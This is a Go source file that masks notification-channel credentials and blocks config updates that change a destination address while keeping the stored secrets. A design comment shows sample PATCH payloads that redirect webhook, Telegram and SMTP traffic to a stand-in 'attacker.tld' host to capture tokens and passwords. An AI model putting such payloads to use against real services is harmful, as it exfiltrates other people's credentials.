package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for a masked value. When the API echoes
// credentials it replaces the real content with a value carrying this prefix,
// and when the update endpoint receives a value with this prefix it understands
// it as "keep the stored original value unchanged".
//
// A prefix is used rather than an empty string or a fixed constant so that a bit
// of identifying information can be carried along (see MaskedValue), letting the
// user tell "which robot this is" without re-pasting the secret.
const MaskedPrefix = "__masked__"

// MaskedValue produces a masked value:
//
//	"__masked__"              the original is too short, give no hint
//	"__masked__:…ab12cd"      carries the last 6 characters of the original as an identifying hint
//
// Exposing only the last 6 characters is a deliberate choice: the identifying
// information of a Webhook URL is in its tail (e.g. WeCom's key, Feishu's robot
// id), while the prefix part is the same across robots and has no identifying
// value. The last 6 characters are not enough to reconstruct the credential, but
// are enough for the configurer to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. unchanged after the API echo).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with this channel's credential fields replaced by masked values.
//
// An unknown channel type returns an empty map rather than the original config —
// better to have the UI show "config unavailable" than to spit the whole
// potentially credential-bearing original content back out when the channel type
// cannot be identified.
// Non-credential fields are kept as-is so the UI can display them normally.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// A nested structure like headers is treated as one credential as a whole:
		// judging each sub-key would require every channel to declare another set
		// of "which sub-keys are credentials" rules, a complexity far outweighing the benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination address
// changed, but the caller did not take a stance on the credential fields".
// Returning it rather than silently allowing or silently dropping credentials, see PrepareConfigUpdate for the reason.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // the destination keys that changed
	Missing []string // the credential keys with no explicit stance
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "the destination address (" + strings.Join(e.Changed, ", ") + ") changed; please re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") at the same time: fill in new values, or explicitly leave them empty to indicate credentials are no longer needed. " +
		"The original credentials are valid only for the old address, and continuing to use them means handing them to the new address."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive case of a "destination address change".
//
// It replaces bare MergeConfig on the channel-update path, solving this
// empirically viable path: the destination address (where messages go) and the
// credentials (what identity sends them) are two independent sets of fields,
// while MergeConfig keeps the stored original value for any "unmentioned key".
// So anyone who can PATCH a channel could, by **changing only the address and
// saying nothing about the credentials**, make the server send the real stored
// credentials to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<realToken>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → username and password handed over after STARTTLS
//
// This path is completely silent, does not rely on redirects (so rejecting
// cross-host hops does not stop it), and directly defeats the goal of this
// package's masking mechanism — "credentials are not echoed back to the browser".
//
// Rule: as soon as a destination key is changed to a new value, the caller must
// take an explicit stance on **every** credential key:
//   - give a new value → use the new value
//   - explicitly pass an empty string → the field no longer needs a credential (preserves clear semantics)
//   - echo back the masked value / simply not mention the key → reject
//
// The third is also rejected because the meaning of a "masked value" is exactly
// "keep using the old credential", and the old credential is valid only for the
// old address. "Automatically dropping the credential" is deliberately not done
// here — for optional credential fields (webhook's headers, email's password)
// that would silently become "auth is gone but the endpoint returns 200", harder
// to troubleshoot than an error. Better to make the operator fill it in once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel type %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (e.g. webhook's headers is an object) has
	// a masked literal embedded in it, the caller has stuffed the "keep original"
	// sentinel inside the structure. MergeConfig only recognizes "a string with
	// the prefix" as masked, so this shape would be stored as-is like an ordinary
	// object — the literal "__masked__" actually lands in the database, and
	// subsequent auth silently fails with no error. Better to reject.
	//
	// This check must come **first**: when the address is unchanged we take an
	// early return, so placing it later would only cover the "changed address"
	// path (the first version got this wrong, and a test caught it directly).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that actually changed. A masked value equals "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// The address is unchanged, do a normal merge (masked values keep the original, empty strings clear, the rest overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// The address changed: require an explicit stance on every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submitting a masked sentinel embedded in a non-string structure.
//
// The masking mechanism assumes "the whole value is a string". An object field
// like webhook's headers can only be masked as a whole (written as the string
// "__masked__") or submitted as a whole; stuffing the sentinel inside the object
// neither expresses "keep unchanged" nor avoids being stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("the content of field %s contains the mask marker %q: this field can only be left empty as a whole to keep the original, or submitted as a whole with a new value, and cannot carry a mask placeholder inside the structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares whether two config values are equivalent. JSON
// serialization is used for comparison to incidentally handle type differences —
// the frontend submits the port as a number, while the database reads it back as
// float64, and a direct == would misjudge.
//
// "Empty" must be normalized before comparison: an empty string and "key absent"
// are the same state in this config model, because MergeConfig treats an empty
// string as an explicit clear and deletes the key. Without normalization, an
// optional destination field that is always left empty (Telegram's base_url is
// the only such field: empty means use the official URL) would take this path —
//
//	on creation base_url:"" is stored  →  the first save has the key deleted by MergeConfig
//	→ on the second save incoming is "", stored lacks the key, judged as "address changed"
//	→ credentials are masked → 400 "the destination address changed; please re-enter the credential fields"
//
// After that every save fails unless the user re-pastes the Bot Token, while they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a config value is "empty".
// The unit must match MergeConfig's clear check (strings.TrimSpace(s) == ""),
// otherwise a gap appears where "MergeConfig thinks it should be deleted while sameConfigValue thinks it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, for updating channel config.
//
// Rules:
//   - a key whose incoming value is masked → keep stored's original value (the user did not change this field)
//   - a key whose incoming value is an empty string → treated as an explicit clear, delete the key
//   - other keys → overwrite with incoming's value
//   - a key in stored but not in incoming → keep (partial-update semantics)
//
// Whether an empty string counts as "clear" needs to be explicit: the frontend
// form submits unfilled fields as empty strings, and treating them as valid
// values to write would actually clear a field "left empty to keep the original".
// Explicit clear is chosen here, because when clearing a misconfigured field the
// user has no other way to express it (a dragged field could distinguish "not
// provided" from "provided empty", but the UI does not use that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unchanged, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
